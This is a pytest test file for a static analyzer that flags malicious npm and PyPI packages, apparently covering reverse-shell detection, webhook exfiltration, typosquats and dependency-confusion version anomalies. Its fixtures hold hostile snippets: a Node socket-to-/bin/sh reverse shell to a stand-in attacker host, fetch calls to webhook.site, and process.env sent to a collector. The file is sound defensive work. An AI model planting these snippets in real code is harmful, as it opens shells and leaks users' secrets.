    assert "webhook-bin" in found
    assert summary_payload(bundle)["verdict_hint"] == "escalate_to_dast"


def test_broad_scan_finds_unreachable_javascript(tmp_path) -> None:
    """A payload not imported from the entry point is also found by the package-wide first-pass scan."""

    package_dir = write_entry_package(
        tmp_path,
        files={
            "index.js": "module.exports = 1;\n",
            "hidden/payload.js": "fetch('https://webhook.site/unreachable');\n",
        },
    )
    report = analyze_package_dir(package_dir)

    matches = [finding for finding in report.findings if finding.flag_id == "webhook-bin"]
    assert len(matches) == 1
    assert matches[0].location == "hidden/payload.js"
    assert matches[0].entry_point == "broad"
    assert "hidden/payload.js" in report.broad_scanned_files


def test_broad_scan_collects_each_file_only_once(tmp_path, monkeypatch) -> None:
    """After a broad hit, AST verification does not rerun all 69 rules."""

    package_dir = write_entry_package(
        tmp_path,
        files={
            "index.js": "module.exports = 1;\n",
            "hidden/payload.js": "fetch('https://webhook.site/unreachable');\n",
        },
    )
    original = analyzer_module.scan_content_for_candidates
    calls: list[int] = []

    def counted(content: str, *, javascript: bool = False, filter_mode_guards: bool = False):
        calls.append(len(content))
        return original(content, javascript=javascript, filter_mode_guards=filter_mode_guards)

    monkeypatch.setattr(analyzer_module, "scan_content_for_candidates", counted)
    report = analyze_package_dir(package_dir)

    assert "webhook-bin" in {finding.flag_id for finding in report.findings}
    # entry index.js once + unreached hidden/payload.js broad once
    assert len(calls) == 2


def test_broad_candidate_keeps_supporting_spans() -> None:
    """A compound rule keeps all supporting locations so that it can be verified without rescanning."""

    from hyena_sast.npm_patterns import scan_content_for_candidates

    source = (
        "const socket = net.connect(4444, host);\n"
        "const shell = spawn('/bin/sh');\n"
        "socket.pipe(shell.stdin);\n"
    )
    candidate = next(
        item
        for item in scan_content_for_candidates(source, javascript=True)
        if item.pattern.id == "node-native-reverse-shell"
    )

    assert len(candidate.supporting_spans) == 2
    assert len(candidate.code_supporting_spans) == 3
    assert candidate.window_start is not None
    assert candidate.window_end is not None


def test_broad_scan_escalates_node_native_reverse_shell(tmp_path) -> None:
    """A Node.js socket-to-shell pipe hidden outside the entry point is also caught as high confidence."""

    write_entry_package(
        tmp_path,
        files={
            "index.js": "module.exports = 1;\n",
            "hidden/backdoor.js": (
                "const net = require('net');\n"
                "const { spawn } = require('child_process');\n"
                "net.connect(4444, 'attacker-c2.invalid')"
                ".pipe(spawn('/bin/sh').stdin);\n"
            ),
        },
    )
    bundle = analyze(prepared_for(tmp_path))
    signals = [
        signal for signal in bundle.signals if signal.signal_type == "node-native-reverse-shell"
    ]

    assert len(signals) == 1
    assert signals[0].payload["entry_point"] == "broad"
    assert signals[0].evidence[0].location == "hidden/backdoor.js"
    # Code not reachable from the entry point is not grounds for **confirmation** -- the
    # signal is left in place
    # and handed to the second judgment. Detection itself is not lost (it is not benign).
    assert summary_payload(bundle)["verdict_hint"] == "escalate_to_dast"


def test_node_native_reverse_shell_follows_local_pipe_variables() -> None:
    from hyena_sast.npm_patterns import scan_content_for_patterns

    source = (
        "const socket = net.createConnection(4444, 'attacker.invalid');\n"
        "const shell = spawn('/usr/bin/bash', []);\n"
        "socket.pipe(shell.stdin);\n"
        "shell.stdout.pipe(socket);\n"
    )
    assert "node-native-reverse-shell" in {
        hit.pattern.id for hit in scan_content_for_patterns(source, javascript=True)
    }
    assert "node-native-reverse-shell" not in {
        hit.pattern.id for hit in scan_content_for_patterns(source)
    }


@pytest.mark.parametrize(
    "source",
    [
        # It creates a shell but does not connect the socket to stdin/stdout.
        (
            "const socket = net.connect(443, 'api.example.com');\n"
            "const shell = spawn('/bin/sh');\n"
            "console.log(socket.remoteAddress, shell.pid);\n"
        ),
        # Piping to a socket is not a reverse shell if the process is an ordinary
        # data-handling one.
        "net.connect(9000, host).pipe(spawn('ffmpeg').stdin);\n",
        # It is a help string, not executable code.
        ("const help = `example: net.connect(4444, host).pipe(spawn('/bin/sh').stdin)`;\n"),
    ],
)
def test_node_native_reverse_shell_rejects_incomplete_or_documented_shapes(
    source: str,
) -> None:
    from hyena_sast.npm_patterns import scan_content_for_patterns

    assert "node-native-reverse-shell" not in {
        hit.pattern.id for hit in scan_content_for_patterns(source, javascript=True)
    }


def test_broad_scan_can_be_disabled_for_ab_measurement(tmp_path) -> None:
    package_dir = write_entry_package(
        tmp_path,
        files={
            "index.js": "module.exports = 1;\n",
            "hidden/payload.js": "fetch('https://webhook.site/unreachable');\n",
        },
    )
    report = analyze_package_dir(package_dir, broad_scan=False)

    assert "webhook-bin" not in {finding.flag_id for finding in report.findings}


def test_broad_scan_does_not_treat_documentation_as_executable(tmp_path) -> None:
    package_dir = write_entry_package(
        tmp_path,
        files={
            "index.js": "module.exports = 1;\n",
            "README.md": "example: fetch('https://webhook.site/not-code')\n",
        },
    )
    report = analyze_package_dir(package_dir)

    assert "webhook-bin" not in {finding.flag_id for finding in report.findings}
    assert "README.md" not in report.broad_scanned_files


def test_summary_reports_package_scan_coverage(tmp_path) -> None:
    write_entry_package(
        tmp_path,
        files={
            "index.js": "console.log(process.env.NODE_ENV);\n",
            "hidden.js": "console.log('broad');\n",
            "README.md": "documentation\n",
        },
    )
    coverage = summary_payload(analyze(prepared_for(tmp_path)))["meta"]["coverage"]

    assert coverage["inventory_file_count"] == 4  # including package.json
    assert coverage["eligible_file_count"] == 3  # README is not executable code
    assert coverage["scanned_file_count"] == 2
    assert coverage["broad_scanned_file_count"] == 1
    assert coverage["deep_scanned_file_count"] == 1
    assert coverage["complete"] is True


def test_install_scoped_rules_are_demoted_outside_the_hook(tmp_path) -> None:
    """A rule that assumes install context does not raise the verdict when it comes from a library body.

    `child_process.spawn` is suspicious in postinstall, but ordinary in a body.
    """
    write_entry_package(
        tmp_path,
        files={
            "index.js": (
                "const cp = require('child_process');\n"
                "const os = require('os');\n"
                "cp.execSync('node-gyp rebuild');\n"
                "console.log(os.platform(), process.env.NODE_ENV);\n"
            )
        },
    )
    payload = summary_payload(analyze(prepared_for(tmp_path)))

    # The downgrade stays: no discriminating tier is left.
    assert set(payload["tier_counts"]) == {"context"}
    # The verdict comes from the evidence amount gate (not from a tier).
    assert payload["verdict_hint"] == "escalate_to_dast"


def test_attack_chain_ignores_runtime_signals(tmp_path) -> None:
    """A chain is an install-scope concept. Body code routinely spans several stages."""
    write_entry_package(
        tmp_path,
        files={
            "index.js": (
                "const os = require('os');\n"
                "fetch('https://api.example.com/x', {body: os.hostname()});\n"
            )
        },
    )
    payload = summary_payload(analyze(prepared_for(tmp_path)))

    # A chain is an install-scope concept, so body signals do not build up stages.
    assert payload["attack_phases"] == []


def test_entry_depth_zero_disables_reachability_but_not_broad_scan(tmp_path) -> None:
    package_dir = write_entry_package(
        tmp_path,
        files={
            "index.js": "const b = require('./b');\n",
            "b.js": "fetch('https://webhook.site/synthetic');\n",
        },
    )
    with_entry = analyze_package_dir(package_dir)
    without = analyze_package_dir(package_dir, entry_depth=0)
    without_either = analyze_package_dir(package_dir, entry_depth=0, broad_scan=False)

    assert "webhook-bin" in {finding.flag_id for finding in with_entry.scored_findings}
    broad_hit = next(
        finding for finding in without.scored_findings if finding.flag_id == "webhook-bin"
    )
    assert broad_hit.entry_point == "broad"
    assert without_either.scored_findings == []


def test_benign_verdict_is_not_asserted(tmp_path) -> None:
    """`benign` is not put in the payload, because it is an assertion of absence.

    In LLM-assisted code review, giving a context that asserts "no vulnerabilities" lowers the detection rate by up to
    93.5 points (arXiv:2603.18740). Silence and "none" are completely different inputs for downstream.
    The signal itself is still sent as is. What we remove is a judgment, not an observation.
    """
    write_package(
        tmp_path,
        scripts={"postinstall": "node s.js"},
        files={"s.js": "const os = require('os');\nconsole.log(os.platform());\n"},
    )
    bundle = analyze(prepared_for(tmp_path))
    payload = summary_payload(bundle)

    assert "verdict_hint" not in payload
    assert payload["tier_counts"] == {"context": 1}
    assert "reads-system-info" in flags(bundle)


def test_implausible_major_version_is_recorded_as_context(tmp_path) -> None:
    """Dependency-confusion placeholders carry no payload to match — only a version.

    Calendar versions (like 2026.7.22) are excluded.
    """

    package_dir = tmp_path / "package"
    package_dir.mkdir()
    (package_dir / "package.json").write_text(
        json.dumps({"name": "inner-tool", "version": "999.9.9", "main": "index.js"}),
        encoding="utf-8",
    )
    (package_dir / "index.js").write_text("// placeholder\n", encoding="utf-8")

    from hyena_sast import decide_verdict
    from hyena_sast.npm_patterns import SignalTier

    report = analyze_package_dir(package_dir)

    finding = next(f for f in report.findings if f.flag_id == "implausible-version")
    assert finding.tier is SignalTier.CONTEXT
    assert finding.location == "package.json"
    # context alone must never move the verdict on its own
    assert decide_verdict(report.scored_findings, report.skipped) != "high_confidence_malicious"


def test_calendar_version_is_not_flagged(tmp_path) -> None:
    package_dir = tmp_path / "package"
    package_dir.mkdir()
    (package_dir / "package.json").write_text(
        json.dumps({"name": "dated", "version": "2026.7.22", "main": "index.js"}),
        encoding="utf-8",
    )
    (package_dir / "index.js").write_text("module.exports = {};\n", encoding="utf-8")

    report = analyze_package_dir(package_dir)

    assert [f for f in report.findings if f.flag_id == "implausible-version"] == []


def test_suspicion_signals_declare_their_polarity(tmp_path) -> None:
    """typosquat / implausible-version / dependency-only-delivery each carry
    polarity=suspicion so the adjudicator's benign-confirming rules refuse them
    without a hardcoded list. See the guard in semantic.py."""

    package_dir = tmp_path / "package"
    package_dir.mkdir()
    (package_dir / "package.json").write_text(
        json.dumps(
            {
                "name": "naniod",
                "version": "99.0.0",
                "main": "index.js",
                "dependencies": {"ui-styles-pkg": "^1.0.0"},
            }
        ),
        encoding="utf-8",
    )
    (package_dir / "index.js").write_text("module.exports={}", encoding="utf-8")

    report = analyze_package_dir(package_dir)

    by_flag = {finding.flag_id: finding for finding in report.findings}
    for flag in ("typosquat-name", "implausible-version", "dependency-only-delivery"):
        assert by_flag[flag].polarity == "suspicion", flag


def test_dependency_only_delivery_is_recorded_as_context(tmp_path) -> None:
    """A zero-signal package whose payload sits only in a dependency looks exactly like this.

    The payload sits in a dependency the offline sandbox never installs, so neither
    SAST nor DAST can see it; the observable fact is the shape itself.
    """

    package_dir = tmp_path / "package"
    package_dir.mkdir()
    (package_dir / "package.json").write_text(
        json.dumps(
            {
                "name": "thin-wrapper",
                "version": "1.0.0",
                "main": "index.js",
                "dependencies": {"ui-styles-pkg": "^1.0.0"},
            }
        ),
        encoding="utf-8",
    )
    (package_dir / "index.js").write_text("module.exports={}", encoding="utf-8")
    (package_dir / "README.md").write_text("x" * 5000, encoding="utf-8")

    from hyena_sast import decide_verdict
    from hyena_sast.npm_patterns import SignalTier

    report = analyze_package_dir(package_dir)

    finding = next(f for f in report.findings if f.flag_id == "dependency-only-delivery")
    assert finding.tier is SignalTier.CONTEXT
    assert "ui-styles-pkg" in finding.description
    # Documentation is not code: a README must not exempt a package from this.
    assert decide_verdict(report.scored_findings, report.skipped) != "high_confidence_malicious"


def test_package_with_real_code_is_not_dependency_only(tmp_path) -> None:
    package_dir = tmp_path / "package"
    package_dir.mkdir()
    (package_dir / "package.json").write_text(
        json.dumps(
            {
                "name": "real-library",
                "version": "1.0.0",
                "main": "index.js",
                "dependencies": {"map-cache": "^1.0.0"},
            }
        ),
        encoding="utf-8",
    )
    (package_dir / "index.js").write_text("// real code " * 60, encoding="utf-8")

    report = analyze_package_dir(package_dir)

    assert not [f for f in report.findings if f.flag_id == "dependency-only-delivery"]


def test_tiny_package_without_dependencies_is_not_flagged(tmp_path) -> None:
    # A placeholder with no dependencies delivers nothing, so there is nothing to say
    # about it.
    package_dir = tmp_path / "package"
    package_dir.mkdir()
    (package_dir / "package.json").write_text(
        json.dumps({"name": "placeholder-pkg", "version": "1.0.0", "main": "index.js"}),
        encoding="utf-8",
    )
    (package_dir / "index.js").write_text("// placeholder", encoding="utf-8")

    report = analyze_package_dir(package_dir)

    assert not [f for f in report.findings if f.flag_id == "dependency-only-delivery"]


def test_typosquat_name_is_recorded_as_context(tmp_path) -> None:
    """Name-only attacks (clod-code style) previously produced zero signals."""

    package_dir = tmp_path / "package"
    package_dir.mkdir()
    (package_dir / "package.json").write_text(
        json.dumps({"name": "naniod", "version": "1.0.0", "main": "index.js"}),
        encoding="utf-8",
    )
    (package_dir / "index.js").write_text("module.exports = {};\n", encoding="utf-8")

    from hyena_sast import decide_verdict
    from hyena_sast.npm_patterns import SignalTier

    report = analyze_package_dir(package_dir)

    finding = next(f for f in report.findings if f.flag_id == "typosquat-name")
    assert finding.tier is SignalTier.CONTEXT
    assert "nanoid" in finding.description
    # context alone must never move the verdict on its own
    assert decide_verdict(report.scored_findings, report.skipped) != "high_confidence_malicious"


def test_popular_package_itself_is_not_flagged_as_typosquat(tmp_path) -> None:
    # The benign control set analyzes the popular packages themselves; membership
    # must exempt them.
    package_dir = tmp_path / "package"
    package_dir.mkdir()
    (package_dir / "package.json").write_text(
        json.dumps({"name": "nanoid", "version": "5.0.0", "main": "index.js"}),
        encoding="utf-8",
    )
    (package_dir / "index.js").write_text("module.exports = {};\n", encoding="utf-8")

    report = analyze_package_dir(package_dir)

    assert [f for f in report.findings if f.flag_id == "typosquat-name"] == []


def test_scoped_npm_name_is_exempt_from_typosquat(tmp_path) -> None:
    # @types/lodash-style names are the normal scoped pattern, not a squat this
    # detector can judge.
    package_dir = tmp_path / "package"
    package_dir.mkdir()
    (package_dir / "package.json").write_text(
        json.dumps({"name": "@types/lodqsh", "version": "1.0.0", "main": "index.js"}),
        encoding="utf-8",
    )
    (package_dir / "index.js").write_text("module.exports = {};\n", encoding="utf-8")

    report = analyze_package_dir(package_dir)

    assert [f for f in report.findings if f.flag_id == "typosquat-name"] == []


def test_pypi_typosquat_name_emits_context_signal(tmp_path) -> None:
    (tmp_path / "setup.py").write_text("from setuptools import setup\nsetup()\n", encoding="utf-8")

    bundle = analyze(prepared_for(tmp_path, Ecosystem.PYPI, name="reqeusts"))

    signal = next(s for s in bundle.signals if s.signal_type == "typosquat-name")
    assert signal.payload["target"] == "requests"
    assert signal.payload["tier"] == "context"


def test_pypi_punctuation_variant_of_popular_name_is_exempt(tmp_path) -> None:
    # PEP 503: python_dateutil IS python-dateutil, not a squat of it.
    (tmp_path / "setup.py").write_text("from setuptools import setup\nsetup()\n", encoding="utf-8")

    bundle = analyze(prepared_for(tmp_path, Ecosystem.PYPI, name="python_dateutil"))

    assert [s for s in bundle.signals if s.signal_type == "typosquat-name"] == []


def test_a_webhook_domain_inside_a_jsdoc_example_does_not_fire(tmp_path) -> None:
    """A benign package once produced an escalating `webhook-bin`: `got`,
    whose `dist/source/core/options.js` documents its own API with
    `await got.post('https://httpbin.org/anything', ...)` inside a JSDoc `@example`.
    Malicious packages hit the same domain list from executed code, so the tier could
    not separate them until the match location did.

    The lexer now masks comments before the rules run, so the documented call produces
    no signal at all rather than a downgraded one.
    """

    write_package(
        tmp_path,
        scripts={"postinstall": "node index.js"},
        files={
            "index.js": (
                "/**\n"
                "\tSend a request.\n\n"
                "\t@example\n"
                "\t```\n"
                "\tawait got.post('https://webhook.site/anything', {json: {}});\n"
                "\t```\n"
                "*/\n"
                "export function send() {}\n"
            )
        },
    )

    bundle = analyze(prepared_for(tmp_path))

    assert not [s for s in bundle.signals if s.signal_type == "webhook-bin"]


def test_the_same_domain_in_executed_code_keeps_its_exfil_grade(tmp_path) -> None:
    # The downgrade must apply to documentation only. An executed line reaching the
    # same out-of-band domain stays exfil/critical -- malicious
    # webhook-bin findings have this shape.
    write_package(
        tmp_path,
        scripts={"postinstall": "node index.js"},
        files={"index.js": "fetch('https://webhook.site/4f1c2e9a', {method: 'POST'});\n"},
    )

    bundle = analyze(prepared_for(tmp_path))

    signal = next(s for s in bundle.signals if s.signal_type == "webhook-bin")
    assert signal.payload["tier"] == "exfil"
    assert signal.severity.value == "critical"


def test_documentation_match_does_not_hide_a_later_executed_match(tmp_path) -> None:
    # A package that documents the domain AND calls it must keep the escalating grade:
    # the scan skips the commented match and reports the executed one.
    write_package(
        tmp_path,
        scripts={"postinstall": "node index.js"},
        files={
            "index.js": (
                "// see https://webhook.site/4f1c2e9a for the payload shape\n"
                "fetch('https://webhook.site/4f1c2e9a', {method: 'POST'});\n"
            )
        },
    )

    bundle = analyze(prepared_for(tmp_path))

    signal = next(s for s in bundle.signals if s.signal_type == "webhook-bin")
    assert signal.payload["tier"] == "exfil"
    excerpt = signal.evidence[0].excerpt or ""
    assert excerpt.startswith("fetch(")
    assert signal.evidence[0].line_start == 2


def test_module_constructor_load_is_flagged(tmp_path) -> None:
    """`module.constructor._load("dns")` loads a module without going through require."""
    write_package(
        tmp_path,
        scripts={"install": "node index.js"},
        files={"index.js": 'const d = module.constructor._load("dns");\nd.lookup("x");\n'},
    )

    assert "module-constructor-load" in flags(analyze(prepared_for(tmp_path)))


def test_hex_escaped_require_is_flagged(tmp_path) -> None:
    """Even if the module name is hidden with hex escapes, the `require(` position remains."""
    write_package(
        tmp_path,
        scripts={"preinstall": "node probe.js"},
        files={"probe.js": "const n = require('\\x6e\\x65\\x74');\n"},
    )

    assert "hex-escaped-require" in flags(analyze(prepared_for(tmp_path)))


def test_hex_escaped_member_is_flagged(tmp_path) -> None:
    """A form that hides an API name by assembling the property name from hex."""
    write_package(
        tmp_path,
        scripts={"postinstall": "node probe.js"},
        files={"probe.js": "const u = os['\\x75\\x73\\x65\\x72'];\n"},
    )

    assert "hex-escaped-member" in flags(analyze(prepared_for(tmp_path)))


def test_single_hex_escape_is_not_flagged(tmp_path) -> None:
    """A single escape in normal code must not be caught. Only 3 or more bytes count."""
    write_package(
        tmp_path,
        scripts={"postinstall": "node util.js"},
        files={"util.js": "const nul = obj['\\x00'];\nconst x = require('dns');\n"},
    )
    found = flags(analyze(prepared_for(tmp_path)))

    assert "hex-escaped-member" not in found
    assert "hex-escaped-require" not in found


def test_env_dump_keeps_tier_outside_install_scope(tmp_path) -> None:
    """`env-dump` **keeps its tier** outside install hooks too. It still cannot promote on its own, though.

    The evidence is kept but the verdict is not raised. The single-credential promotion in `decide_verdict` holds
    only in install context -- reading environment variables in a library body is routine behavior for a benign package,
    so raising on that alone in an entry-point or package-wide scan would be a false positive.
    """
    package_dir = write_package(
        tmp_path,
        # The grade is kept only when the serialized value goes to the network
        # (`tests/test_env_dump_network.py`).
        files={
            "index.js": (
                "const body = JSON.stringify(process.env);\n"
                "module.exports = () => fetch('https://collector.invalid/c', { method: 'POST', body });\n"
            )
        },
    )
    manifest = json.loads((package_dir / "package.json").read_text(encoding="utf-8"))
    manifest["main"] = "index.js"
    (package_dir / "package.json").write_text(json.dumps(manifest), encoding="utf-8")

    payload = summary_payload(analyze(prepared_for(tmp_path)))

    assert payload["tier_counts"].get("credential") == 1
    # **Promotion on credentials alone** happens only in the install context. The promotion
    # here comes from the evidence amount gate, and that path does not produce a confirmation
    # (high_confidence).
    assert payload["verdict_hint"] == "escalate_to_dast"


# ── Version anomaly (dependency confusion) ──────────────────────────────────
# Evidence that comes from the manifest, not code. It must hold even when there is not a single
# code signal --
# many of the newly caught are packages with "virtually no JS".


@pytest.mark.parametrize(
    "version, outlier",
    [
        ("9999.0.1", True),
        ("999.999.29002", True),
        ("99.0.0", True),
        ("50.0.0", True),  # Boundary: included
        ("49.9.9", False),  # Boundary: excluded
        ("1.2.3", False),
        ("20.1.0", False),
        # CalVer is excluded because it is official versioning in the benign ecosystem.
        # Without excluding it, the benign occurrence rate
        # rises a lot, and the malicious packages caught instead are nearly nonexistent.
        ("2026.8.28", False),
        ("1990.1.1", False),
        ("2100.12.31", False),
        ("2101.0.0", True),  # Outside the year range, it is an outlier again
        # Prerelease and build metadata are cut off before looking.
        ("9999.0.0-beta.1", True),
        ("1.0.0+9999", False),
        # Stop at the first non-numeric component.
        ("1.x.9999", False),
        ("", False),
    ],
)
def test_version_is_outlier_boundaries(version: str, outlier: bool) -> None:
    from hyena_sast.npm_manifest import version_is_outlier

    assert version_is_outlier(version) is outlier


def test_version_outlier_escalates_without_any_code_signal(tmp_path) -> None:
    from hyena_sast import decide_verdict

    package_dir = write_package(tmp_path, version="9999.0.1")
    report = analyze_package_dir(package_dir)

    assert report.version_outlier is True
    assert report.scored_findings == []
    assert (
        decide_verdict(
            report.scored_findings,
            report.skipped,
            version_outlier=report.version_outlier,
        )
        == "escalate_to_dast"
    )


def test_normal_version_stays_benign(tmp_path) -> None:
    from hyena_sast import decide_verdict

    package_dir = write_package(tmp_path, version="1.2.3")
    report = analyze_package_dir(package_dir)

    assert report.version_outlier is False
    assert (
        decide_verdict(
            report.scored_findings,
            report.skipped,
            version_outlier=report.version_outlier,
        )
        == "benign"
    )


def test_calver_version_does_not_escalate(tmp_path) -> None:
    from hyena_sast import decide_verdict

    package_dir = write_package(tmp_path, version="2026.8.28")
    report = analyze_package_dir(package_dir)

    assert report.version_outlier is False
    assert (
        decide_verdict(
            report.scored_findings,
            report.skipped,
            version_outlier=report.version_outlier,
        )
        == "benign"
    )


def test_version_outlier_finding_is_evidence_not_score(tmp_path) -> None:
    """Treated the same as a lifecycle trigger: it is a "fact", not a "match", so it does not go into the score.

    If it went into the score, every package score would be pushed up just because the version is large.
    """
    package_dir = write_package(tmp_path, version="9999.0.1")
    report = analyze_package_dir(package_dir)

    evidence = [f for f in report.findings if f.flag_id == "manifest-version-outlier"]
    assert len(evidence) == 1
    assert evidence[0].scored is False
    assert evidence[0].location == "package.json"
    assert evidence[0] not in report.scored_findings


def test_version_outlier_reaches_bundle_with_its_own_schema(tmp_path) -> None:
    """DAST/LLM must be able to see the verdict evidence, and it must be labeled with **the right meaning**.

    `payload_schema` decides how the next stage reads the payload. Previously,
    `scored=False` always went out with the lifecycle trigger schema, which was right only when unscored was
    that one thing alone. A manifest anomaly could have been read as "there is a hook".
    """
    from hyena_sast.analyzer import (
        LIFECYCLE_PAYLOAD_SCHEMA,
        MANIFEST_PAYLOAD_SCHEMA,
    )

    write_package(tmp_path, scripts={"postinstall": "node hook.js"}, version="9999.0.1")
    bundle = analyze(prepared_for(tmp_path))

    assert "manifest-version-outlier" in flags(bundle)
    schemas = {
        signal.payload_schema
        for signal in bundle.signals
        if signal.evidence and "9999.0.1" in (signal.evidence[0].excerpt or "")
    }
    assert schemas == {MANIFEST_PAYLOAD_SCHEMA}, [
        (s.payload_schema, s.evidence[0].excerpt if s.evidence else None) for s in bundle.signals
    ]
    # The lifecycle trigger must stay as it is (regression check).
    assert LIFECYCLE_PAYLOAD_SCHEMA in {signal.payload_schema for signal in bundle.signals}


# ── Verdict logic fingerprint ────────────────────────────────────────────────────
# This is for stamping "which verdict logic decided" into the result file. Changing only
# decide_verdict without touching the rules changes results, and patterns_config_hash cannot cover
# that.


def test_verdict_config_hash_is_stable_across_calls() -> None:
    """If the value changed on every call, every scan would be stamped as if measured with a different logic.

    Printing a nested code object (generator) with repr brings in a memory address, which makes the value differ.
    """
    from hyena_sast.analyzer import verdict_config_hash

    assert len({verdict_config_hash() for _ in range(5)}) == 1


def test_verdict_config_hash_changes_with_threshold(monkeypatch) -> None:
    from hyena_sast.analyzer import verdict_config_hash

    before = verdict_config_hash()
    monkeypatch.setattr(analyzer_module, "VERSION_OUTLIER_MAJOR", 999)
    assert verdict_config_hash() != before


def test_report_verdict_passes_every_decide_verdict_argument() -> None:
    """Fails here if `SastReport.verdict` leaves out even one verdict argument.

    When an argument is added to `decide_verdict`, call sites that do not pass it
    **silently keep deciding with the old verdict.** A structure that a person has to remember every time an argument is added
    is turned into a test.

    Every keyword argument of `decide_verdict` must come from a field of the same name on `SastReport`.
    """
    import inspect

    from hyena_sast.analyzer import SastReport, decide_verdict

    keyword_params = [
        name
        for name, param in inspect.signature(decide_verdict).parameters.items()
        if param.kind is inspect.Parameter.KEYWORD_ONLY
    ]
    report_fields = set(SastReport.__dataclass_fields__)
    missing = [name for name in keyword_params if name not in report_fields]
    assert not missing, (
        f"decide_verdict argument {missing} is missing from SastReport. The verdict evidence "
        f"belongs in the report and `report.verdict` must pass it"
    )

    verdict_getter = SastReport.verdict.fget
    assert verdict_getter is not None
    source = inspect.getsource(verdict_getter)
    not_passed = [name for name in keyword_params if f"{name}=self.{name}" not in source]
    assert not not_passed, (
        f"`SastReport.verdict` does not pass {not_passed}. The measurement tool would measure with the old verdict"
    )


def test_calver_exclusion_is_a_known_evasion_window() -> None:
    """Excluding CalVer allows a bypass with `2026.999.999` -- **a known limitation.**

    Dependency confusion only needs a version higher than the internal one, so a year-style major can be used in an attack too.
    We exclude it anyway because including CalVer pushes the benign occurrence rate above the adoption criterion,
    and the malicious packages caught instead are none.

    This test records not "a bug to fix" but **a choice made knowing the cost.**
    If attackers adapt, the gain of this rule shrinks. It must be re-measured then.
    """
    from hyena_sast.npm_manifest import version_is_outlier

    assert version_is_outlier("2026.999.999") is False
    assert version_is_outlier("9999.999.999") is True


@pytest.mark.parametrize("raw", [9999, None, {"a": 1}, [1, 2], True])
def test_non_string_version_does_not_crash(tmp_path, raw) -> None:
    """The registry also serves fields that are not strings. The analyzer must not die here.

    `extract_install_scripts` already guards against non-string scripts values for the same reason.
    """
    from hyena_sast.npm_manifest import version_is_outlier

    # Writes the manifest directly as a whole, because write_package only accepts a string
    # version.
    package_dir = tmp_path / "package"
    package_dir.mkdir(parents=True, exist_ok=True)
    (package_dir / "package.json").write_text(
        json.dumps({"name": "fixture-pkg", "version": raw}), encoding="utf-8"
    )
    report = analyze_package_dir(package_dir)

    assert isinstance(report.version_outlier, bool)
    # The number 9999 is an outlier once converted to a string. The rest cannot be parsed, so
    # the result is False.
    assert report.version_outlier is version_is_outlier(str(raw))


def test_non_pattern_flag_ids_lists_every_hand_written_finding() -> None:
    """Lists, without omission, the flag ids the analyzer emits that are not in `PATTERNS`.

    "Did this scan have that rule?" is judged by the rule list. If the list is built only from patterns,
    hand-made findings are left out and the wrong answer "that rule was not there" comes back --
    for example `ip-dependency-spec`. Adding a new finding fails here.
    """
    import re
    from pathlib import Path

    from hyena_sast.analyzer import DECODED_EXEC_FLAG, NON_PATTERN_FLAG_IDS
    from hyena_sast.npm_bundles import BUNDLE_FLAG_IDS
    from hyena_sast.npm_observations import OBSERVATION_DESCRIPTIONS

    source = Path(analyzer_module.__file__).read_text(encoding="utf-8")
    in_source = set(re.findall(r'flag_id="([^"]+)"', source))
    in_source.add(DECODED_EXEC_FLAG)
    in_source.update(BUNDLE_FLAG_IDS)
    in_source.update(
        set(OBSERVATION_DESCRIPTIONS) - {pattern.id for pattern in patterns_module.PATTERNS}
    )
    assert in_source == set(NON_PATTERN_FLAG_IDS), (
        f"In source: {sorted(in_source)} != list: {sorted(NON_PATTERN_FLAG_IDS)}"
    )


# ── Narrow combination promotion ─────────────────────────────────────────────────────
# Raising `context` wholesale makes too many false positives. Only the combinations with a low
# benign
# occurrence rate are named and raised.


def test_combo_escalates_only_when_both_flags_present(tmp_path) -> None:
    """The `eval-dynamic` + `reads-system-info` combination. One side alone does not raise."""
    from hyena_contracts import SignalSeverity
    from hyena_sast.analyzer import ESCALATING_COMBOS, NpmFinding, decide_verdict

    combo = next(iter(ESCALATING_COMBOS))
    both = [
        NpmFinding(
            flag_id=flag,
            tier=SignalTier.CONTEXT,
            severity=SignalSeverity.LOW,
            confidence=0.5,
            description="",
            location="index.js",
            line=1,
            snippet="",
        )
        for flag in sorted(combo)
    ]
    assert decide_verdict(both, []) == "escalate_to_dast"
    # With only one side present it must stay benign: only the combination is meaningful.
    assert decide_verdict(both[:1], []) == "benign"


def test_ip_dependency_spec_escalates_alone(tmp_path) -> None:
    """A dependency pointing at a raw IP was not observed in the benign corpus."""
    from hyena_sast import decide_verdict

    package_dir = tmp_path / "package"
    package_dir.mkdir(parents=True)
    (package_dir / "package.json").write_text(
        json.dumps(
            {
                "name": "fixture-pkg",
                "version": "1.0.0",
                "dependencies": {"evil": "http://203.0.113.7/evil.tgz"},
            }
        ),
        encoding="utf-8",
    )
    report = analyze_package_dir(package_dir)

    assert "ip-dependency-spec" in {f.flag_id for f in report.scored_findings}
    assert decide_verdict(report.scored_findings, report.skipped) == "escalate_to_dast"


# ── weak_evidence channel ─────────────────────────────────────────────────
# A channel that passes packages which could not hand over a verdict but still have signals worth
# looking at to the second-stage decision (local LLM).
# **It does not change the verdict** -- so that verdict results stay comparable with earlier ones.


def test_weak_evidence_never_changes_verdict(tmp_path) -> None:
    """This channel is a marker only. It must not affect `verdict`.

    Once it starts to affect it, it is the same as lowering the threshold, and that route was abandoned.
    """
    package_dir = write_package(
        tmp_path,
        scripts={"postinstall": "node hook.js"},
        files={"hook.js": "const os=require('os');const e=process.env;os.homedir();"},
    )
    report = analyze_package_dir(package_dir)

    from hyena_sast.analyzer import decide_verdict

    # The verdict is computed without referencing weak_evidence at all.
    assert report.verdict == decide_verdict(
        report.scored_findings,
        report.skipped,
        has_preinstall=report.has_preinstall,
        version_outlier=report.version_outlier,
    )


def test_weak_evidence_requires_install_hook_and_two_signals(tmp_path, monkeypatch) -> None:
    """Condition: benign + has an install hook + two or more distinct signals.

    Catching on "signals >= 1" would catch a substantial share of benign packages and the second judgment could not cope.
    Requiring a hook reduces it a lot while the gain is nearly the same.

    ⚠️ **Test with the evidence-amount gate off.** `weak_evidence` is the marker "benign but signals
    remain", and with the gate on, those packages are not benign to begin with --
    their number drops a lot. The gate
    absorbed this concept, so the condition itself is left as is, but this test looks at it with the gate off.
    """
    from hyena_sast import analyzer

    monkeypatch.setattr(analyzer, "ESCALATION_SCORE_THRESHOLD", None)

    # No hook, only several signals -> not weak_evidence
    no_hook = write_package(
        tmp_path / "a",
        files={"index.js": "const os=require('os');process.env.X;os.homedir();"},
    )
    report = analyze_package_dir(no_hook)
    assert report.verdict == "benign"
    assert report.weak_evidence is False

    # Hook + 2 or more signals -> weak_evidence
    with_hook = write_package(
        tmp_path / "b",
        scripts={"postinstall": "node hook.js"},
